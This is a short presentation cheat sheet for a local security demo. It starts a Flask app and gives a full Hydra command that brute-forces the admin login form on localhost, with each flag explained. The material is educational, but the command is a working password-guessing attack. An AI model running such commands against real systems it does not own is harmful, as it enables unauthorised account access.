# Demo Cheat Sheet

Use these commands during your presentation to look like a pro!

## 1. Start the Server
```bash
python app.py
```

## 2. The Hydra Attack Command
Type (or copy-paste) this into your terminal to launch the attack:

```bash
hydra -V -f -l admin -P wordlists/passwords.txt -s 5000 127.0.0.1 http-post-form "/login:username=^USER^&password=^PASS^:S=Access Granted"
```

### Breakdown of the Command (for your explanation):
- `hydra`: The tool name.
- `-V`: **Verbose** mode (shows us what it's doing).
- `-f`: **Fast exit** (stop as soon as the password is found).
- `-l admin`: The **User** we are attacking.
- `-P wordlists/passwords.txt`: The list of **Passwords** to try.
- `-s 5000`: The **Port** number (Flask runs on 5000).
- `127.0.0.1`: The **Target IP** (localhost).
- `http-post-form`: The **Attack Method** (we are attacking a form).
- `"...S=Access Granted"`: The specific rule telling Hydra "If you see 'Access Granted', you win!"

## 3. Reset/Cleanup (Optional)
If you need to clear the screen for a fresh start:
```bash
clear
```


